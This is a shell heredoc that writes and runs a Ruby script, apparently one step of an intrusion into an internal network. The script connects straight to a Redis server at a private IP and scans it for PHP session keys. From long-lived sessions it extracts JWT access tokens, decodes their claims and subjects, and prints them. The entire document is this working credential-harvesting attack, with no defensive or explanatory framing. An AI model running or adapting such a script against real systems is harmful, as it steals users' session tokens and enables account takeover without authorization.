cat > /tmp/r5.rb <<'RB'
require "socket"
require "timeout"
require "base64"
require "json"
H="10.235.174.131"; P=6379
def rr(s)
  line = s.gets; return nil if line.nil?
  t = line[0]; v = line[1..].strip
  case t
  when "+" then v
  when "-" then "ERR:#{v}"
  when ":" then v.to_i
  when "$"
    n = v.to_i; return nil if n < 0
    s.read(n + 2)[0, n]
  when "*"
    n = v.to_i; a = []; n.times { a << rr(s) }; a
  else line.strip
  end
end
def cmd(s, *a)
  s.write("*#{a.size}\r\n" + a.map { |x| "$#{x.to_s.bytesize}\r\n#{x}\r\n" }.join)
  rr(s)
end
Timeout.timeout(100) do
  s = TCPSocket.new(H, P)
  cur = "0"; done = 0; out = []
  while done < 3000 && out.size < 6
    r = cmd(s, "SCAN", cur, "MATCH", "PHPREDIS_SESSION:*", "COUNT", "500")
    cur = r[0]
    (r[1] || []).each do |k|
      done += 1
      ttl = cmd(s, "TTL", k)
      next unless ttl.is_a?(Integer) && ttl > 200000
      v = cmd(s, "GET", k)
      next unless v
      if v =~ /"access_token";s:\d+:"(eyJ[^"]+)"/
        tok = $1
        parts = tok.split(".")
        begin
          pl = JSON.parse(Base64.urlsafe_decode64(parts[1] + "=" * ((4 - parts[1].length % 4) % 4)))
          sub = pl["sub"].to_s
          subdec = ""
          begin
            subdec = Base64.urlsafe_decode64(sub + "=" * ((4 - sub.length % 4) % 4))
          rescue; end
          out << {key: k, ttl: ttl, aud: pl["aud"], jti: pl["jti"], iat: pl["iat"], exp: pl["exp"], sub_len: sub.length, sub_head: subdec[0, 600], tok_len: tok.length}
          puts "SESS #{k} ttl=#{ttl} aud=#{pl["aud"]} jti=#{pl["jti"]} iat=#{pl["iat"]} exp=#{pl["exp"]}"
          puts "  SUB #{subdec[0, 700]}"
        rescue => e
          puts "PARSE ERR #{e.class}: #{e.message}"
        end
      end
      break if out.size >= 6
    end
    break if cur == "0"
  end
  puts "scanned=#{done} hits=#{out.size}"
  s.close
end
RB
timeout 90 ruby /tmp/r5.rb
